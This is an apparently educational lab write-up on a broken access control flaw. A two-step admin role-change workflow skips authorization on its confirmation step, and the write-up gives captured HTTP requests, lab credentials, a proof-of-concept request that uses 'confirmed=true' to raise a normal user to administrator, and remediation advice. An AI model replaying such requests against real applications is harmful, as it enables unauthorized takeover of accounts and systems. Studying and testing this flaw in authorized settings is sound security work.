# Multi-Step Process with No Access Control on One Step

**Difficulty:** Practitioner  
**Category:** Broken Access Control  
**Vulnerability Type:** Missing Function-Level Authorization / Vertical Privilege Escalation  
**Affected Endpoint:** `POST /admin-roles`

## 1. Vulnerability Overview

This lab demonstrates a Broken Access Control vulnerability in a multi-step administrative workflow.

The application allows administrators to upgrade or downgrade user roles through a two-step confirmation process.

During testing, I discovered that the application enforced administrator authorization during the initial step but failed to perform the same authorization check during the confirmation step.

As a result, an authenticated normal user could directly submit the second-step request with `confirmed=true` and upgrade their own account to administrator without having administrative privileges.

This resulted in vertical privilege escalation from a normal user to an administrator.

## 2. Source & Sink Identification

**Source:**

The application accepts user-controlled parameters through the POST body of `/admin-roles`.

```http
POST /admin-roles

action=upgrade&confirmed=true&username=wiener
```

Relevant parameters:

- `action`: Specifies the requested role operation (`upgrade` or `downgrade`).
- `confirmed`: Indicates whether the user has confirmed the operation.
- `username`: Identifies the account whose role will be modified.

**Sensitive Sink:**

The role-changing operation triggered by the confirmation request.

The server processes the requested action and updates the target user's role without properly verifying that the current user has administrator privileges.

## 3. Vulnerable Workflow Analysis

### Step 1 — Identify the Administrative Workflow

First, I logged in using the provided administrator credentials:

```text
Username: administrator
Password: admin
```

I navigated to the Admin Panel and selected `carlos` for a role upgrade.

Using Burp Suite/Caido, I captured the initial request:

```http
POST /admin-roles HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<ADMIN-SESSION>

username=carlos&action=upgrade
```

The server returned:

```http
HTTP/1.1 200 OK
```

Instead of immediately changing the role, the application displayed a confirmation page containing the following HTML:

```html
<form action="/admin-roles" method="POST">
    <input type="hidden" name="action" value="upgrade">
    <input type="hidden" name="confirmed" value="true">
    <input type="hidden" name="username" value="carlos">

    <button type="submit">Yes</button>
</form>
```

This revealed that the application used a two-step process:

1. Submit the initial role-change request.
2. Submit a confirmation request to execute the operation.

### Step 2 — Capture the Confirmation Request

After clicking the confirmation button, I captured the second request:

```http
POST /admin-roles HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<ADMIN-SESSION>
Content-Type: application/x-www-form-urlencoded

action=upgrade&confirmed=true&username=carlos
```

The server responded:

```http
HTTP/1.1 302 Found
Location: /admin
```

Following the redirect to `/admin` showed that `carlos` had successfully become an administrator.

At this point, I understood that the second request directly executed the role-changing operation.

### Step 3 — Test Authorization with a Normal User

I logged out of the administrator account and authenticated using the provided normal user credentials:

```text
Username: wiener
Password: peter
```

Before attempting the confirmation bypass, I tested the endpoint without the `confirmed` parameter:

```http
POST /admin-roles HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<WIENER-SESSION>
Content-Type: application/x-www-form-urlencoded

action=upgrade&username=wiener
```

The server returned:

```http
HTTP/1.1 401 Unauthorized
Content-Type: application/json; charset=utf-8

"Unauthorized"
```

This indicated that the initial request path enforced an authorization check against the normal user.

However, it did not prove that the confirmation path was also protected.

### Step 4 — Bypass the Initial Step and Execute the Confirmation Request Directly

Based on the previously captured administrator workflow, I modified the request by adding:

```text
confirmed=true
```

I also specified my own username as the target.

The resulting request was:

```http
POST /admin-roles HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<WIENER-SESSION>
Content-Type: application/x-www-form-urlencoded

action=upgrade&confirmed=true&username=wiener
```

I sent this request directly using Repeater, without completing the initial step as an administrator.

The server responded:

```http
HTTP/1.1 302 Found
Location: /admin
```

Unlike the previous test, the application accepted the request even though it was submitted using a normal user's session.

### Step 5 — Verify Successful Privilege Escalation

Following the redirect, I accessed:

```http
GET /admin HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<WIENER-SESSION>
```

The server returned:

```http
HTTP/1.1 200 OK
```

The Admin Panel displayed:

```html
<option value='carlos'>carlos (ADMIN)</option>
<option value='administrator'>administrator (ADMIN)</option>
<option value='wiener'>wiener (ADMIN)</option>
```

The `wiener` account was now marked as `ADMIN`.

The lab also displayed:

```text
Congratulations, you solved the lab!
```

This confirmed successful vertical privilege escalation.

## 4. Vulnerable Code Analysis

The observed behavior suggests that the application handled the initial and confirmation requests through separate execution paths.

The authorization check was applied to the initial request but was missing from the confirmation path.

An illustrative representation of the vulnerable logic:

```python
if confirmed != "true":

    # Initial step
    if not current_user.is_admin:
        return "Unauthorized", 401

    # Display confirmation page
    return confirmation_page()

else:

    # Confirmation step
    # Missing administrator authorization check

    change_user_role(username, action)

    return redirect("/admin")
```

This is illustrative pseudocode based on the observed behavior, not the application's actual source code.

The important issue is that the server trusted the client-controlled `confirmed` parameter to select the confirmation path without revalidating the current user's authorization.

### Why the Hidden Input Was Not a Security Control

The confirmation page contained:

```html
<input type="hidden" name="confirmed" value="true">
```

A hidden input is still controlled by the client.

An attacker can:

- Read it using browser developer tools.
- Capture it through Burp Suite or Caido.
- Modify its value.
- Submit the confirmation request directly.

Therefore, hidden form fields must never be treated as proof of authorization.

## 5. Proof of Concept (PoC)

**Prerequisites:**

- An authenticated normal user account.
- Access to the `/admin-roles` endpoint.
- Knowledge of the confirmation request structure from an authorized administrative workflow.

**Exploit Request:**

```http
POST /admin-roles HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<WIENER-SESSION>
Content-Type: application/x-www-form-urlencoded

action=upgrade&confirmed=true&username=wiener
```

**Expected Response:**

```http
HTTP/1.1 302 Found
Location: /admin
```

**Verification:**

Access the administrative endpoint using the same normal user's session:

```http
GET /admin HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<WIENER-SESSION>
```

The Admin Panel should now identify `wiener` as an administrator.

## 6. Payload Breakdown

| Parameter | Purpose |
|---|---|
| `action=upgrade` | Requests a role upgrade. |
| `confirmed=true` | Selects the confirmation execution path. |
| `username=wiener` | Specifies the attacker's own account. |

The critical parameter was:

```text
confirmed=true
```

It allowed the request to reach the confirmation path that was missing the administrator authorization check.

Changing the target username to `wiener` allowed me to elevate my own account instead of modifying another user's account.

## 7. Attack Flow

1. Authenticate using the administrator credentials.
2. Open the Admin Panel and initiate a role upgrade.
3. Capture the initial `POST /admin-roles` request.
4. Capture the subsequent confirmation request.
5. Identify the `confirmed=true` parameter in the confirmation request.
6. Log out of the administrator account.
7. Authenticate using the normal user account (`wiener:peter`).
8. Send the initial request without `confirmed=true` and observe the `401 Unauthorized` response.
9. Replay the confirmation request directly using the normal user's session.
10. Specify the attacker's own username as the target.
11. Observe the `302 Found` response and follow the redirect.
12. Access `/admin` and verify that the normal user has become an administrator.

## 8. Impact

An authenticated low-privileged user could exploit the missing authorization check to upgrade their own account to administrator.

Depending on the application's administrative capabilities, this could allow an attacker to:

- Access administrator-only functionality.
- Manage other user accounts.
- Modify account roles and permissions.
- Access sensitive administrative information.
- Perform other privileged operations.

The demonstrated impact in this lab was vertical privilege escalation from a normal user to an administrator.

## 9. Remediation

### 1. Enforce Authorization on Every Step

Every request that performs a sensitive operation must independently verify the current user's permissions.

Do not rely on authorization checks performed during earlier steps.

### 2. Validate Authorization Before Executing Sensitive Actions

Before changing a user's role, verify that the authenticated user has the required administrative privileges.

For example:

```python
if not current_user.is_admin:
    return "Unauthorized", 401

change_user_role(username, action)
```

The authorization check must apply regardless of whether the request is an initial submission or a confirmation.

### 3. Validate Workflow State Server-Side

The server should independently validate that the operation follows the expected workflow.

Client-controlled parameters such as `confirmed=true` must not establish that previous steps were legitimately completed.

Where necessary, use server-side workflow state or secure, properly bound transaction references.

### 4. Validate the Target and Requested Operation

Verify that the requested target, operation, and current user's permissions are valid before executing the role change.

## 10. Key Learning Points

- A multi-step workflow must enforce authorization at every sensitive step.
- An authorization check in the first request does not protect subsequent requests automatically.
- Hidden HTML inputs are client-controlled and must not be trusted for security decisions.
- Capturing an administrator's workflow can reveal the exact requests used to execute privileged operations.
- Replaying a later workflow request with a low-privileged session can expose missing authorization checks.
- A `401 Unauthorized` response on one request does not prove that the entire workflow is protected.
- Always verify the actual impact by checking whether the sensitive operation succeeded.

### Real-World Testing Takeaway

During an authorized penetration test or bug bounty engagement, do not stop after identifying the initial request of a multi-step workflow.

Capture the complete request sequence and examine every state-changing request independently.

Test whether:

- A later step can be accessed without completing previous steps.
- The current user is authorized to execute that specific operation.
- The requested resource belongs to the current user, where ownership is relevant.
- The server validates the expected workflow state.

Use controlled accounts and test data, and avoid irreversible actions or real financial transactions without explicit authorization.

**The main lesson:** Authorization must be enforced server-side at the point where the sensitive operation is executed, not merely at the beginning of a multi-step workflow.
